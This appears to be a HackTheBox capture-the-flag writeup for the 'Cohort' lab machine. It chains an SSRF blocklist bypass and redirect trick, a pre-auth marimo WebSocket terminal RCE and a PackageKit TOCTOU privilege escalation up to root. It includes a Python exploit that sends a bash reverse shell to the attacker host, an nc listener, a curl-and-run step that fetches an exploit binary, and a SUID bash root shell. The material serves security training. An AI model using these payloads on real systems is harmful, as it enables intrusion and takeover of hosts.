# Cohort — HackTheBox Writeup

![Difficulty](https://img.shields.io/badge/Difficulty-Easy-green)
![OS](https://img.shields.io/badge/OS-Linux-blue)
![Category](https://img.shields.io/badge/Category-Web%20%7C%20RCE%20%7C%20LPE-red)

---

## Overview

Cohort chains two CVEs through an SSRF. The attack runs:

```
SSRF filter bypass
  └─► internal marimo discovery
        └─► pre-auth RCE via unauthenticated WebSocket terminal (CVE-2026-39987)
              └─► PackageKit TOCTOU LPE (CVE-2026-41651)
                    └─► root
```

---

## Environment Variables

Set these once before running any command in this writeup:

```bash
export TARGET_IP="<TARGET_IP>"                     # victim host
export LHOST="<LHOST>"                             # attacker host (tun0)
export LHOST_PORT="9001"                           # reverse shell port
export HOST="cohort.htb"
export NB_HOST="nb-1be3782a8afd3ad5.cohort.htb"
```

---

## 1. Recon

```bash
nmap -A -T4 -p- --min-rate 5000 "$TARGET_IP" -oN scans.txt
echo "$TARGET_IP $HOST" | sudo tee -a /etc/hosts
```

**Findings:**

- Open ports: `22`, `80` (redirects to HTTPS), `443`
- SSL certificate leaks `*.cohort.htb` wildcard

---

## 2. SSRF Discovery

`https://cohort.htb/` exposes a **"Register a report source URL"** form that fetches a URL and reflects the response body. A quick callback confirms the SSRF.

---

## 3. Filter Bypass — `0.0.0.0`

The blocklist catches `127.0.0.1` and `localhost`, but misses `0.0.0.0`, which resolves to loopback on Linux.

| URL | Result |
|-----|--------|
| `http://127.0.0.1/` | Blocked |
| `http://0.0.0.0/` | Returns internal SPA |

---

## 4. Internal Discovery + Redirect Bypass

### 4.1 — 302 Redirector

```python
python3 -c '
import http.server, socketserver, urllib.parse
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        t = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query).get("t", [""])[0]
        self.send_response(302)
        self.send_header("Location", t)
        self.end_headers()
    def log_message(self, *a): pass
socketserver.TCPServer(("0.0.0.0", 80), H).serve_forever()
'
```

### 4.2 — Port Probing

```bash
curl "http://$TARGET_IP/?url=http://[::ffff:7f00:1]:8888/api/version"
```

**Result:** `marimo 0.20.4` → **CVE-2026-39987**

### 4.3 — Vhost Discovery

A vhost leaked from the community Discord: `nb-1be3782a8afd3ad5.cohort.htb` — nginx proxies it directly to the internal marimo instance, **including WebSocket upgrades**.

```bash
echo "$TARGET_IP $NB_HOST" | sudo tee -a /etc/hosts
```

---

## 5. Foothold — CVE-2026-39987

`/terminal/ws` skips authentication entirely — forks a PTY shell directly.

```python
# exploit.py
import os, time, websocket

NB_HOST    = os.environ["NB_HOST"]
LHOST      = os.environ["LHOST"]
LHOST_PORT = os.environ["LHOST_PORT"]

ws = websocket.WebSocket(sslopt={"cert_reqs": 0})
ws.connect(f"wss://{NB_HOST}/terminal/ws")
time.sleep(2)
ws.send(f"bash -c 'bash -i >& /dev/tcp/{LHOST}/{LHOST_PORT} 0<&1 2>&1'\n")
time.sleep(20)
```

```bash
rlwrap nc -lvnp "$LHOST_PORT"
python3 exploit.py
```

**Shell as `marimo`** ✅

---

## 6. User Flag

```bash
cat ~/user.txt
```

```text
<USER_FLAG>
```

---

## 7. Privilege Escalation — CVE-2026-41651

**PackageKit 1.2.8** (vulnerable ≤ 1.3.4). Three bugs chain into a TOCTOU:

```text
1. InstallFiles(SIMULATE, dummy.deb)   → polkit skipped → state = READY
2. InstallFiles(NONE, payload.deb)     → flags/paths overwritten before GLib idle fires
3. GLib idle dispatches                → reads overwritten flags → dpkg installs payload as root
4. Payload postinst                    → chmod +s /bin/bash
```

### 7.1 — Attacker Side

```bash
git clone https://github.com/Vozec/CVE-2026-41651 && cd CVE-2026-41651
python3 -m http.server 8888
```

### 7.2 — Target Side

```bash
curl "http://$LHOST:8888/cve-2026-41651" -o /tmp/exploit && chmod +x /tmp/exploit
/tmp/exploit
/tmp/.suid_bash -p
```

**euid = 0(root)** ✅

---

## 8. Root Flag

```bash
cat /root/root.txt
```

```text
<ROOT_FLAG>
```

---

## 9. Lessons Learned

- **SSRF blocklists always have gaps** — `0.0.0.0`, `0x7f000001`, `127.1`, `[::1]` are all reliable bypasses. Keep five candidates ready before moving on.
- **302 redirects bypass URL validation** — when the fetcher follows redirects without re-checking, you get a free proxy to any internal address.
- **Notebook servers are RCE by design** — `/terminal/ws` without auth is literally a shell. Internal-only binding is not a security boundary when SSRF exists.
- **PackageKit TOCTOU** — the polkit error mid-exploit looks like a failure, but the race already landed. Read the source, not just the output.

---


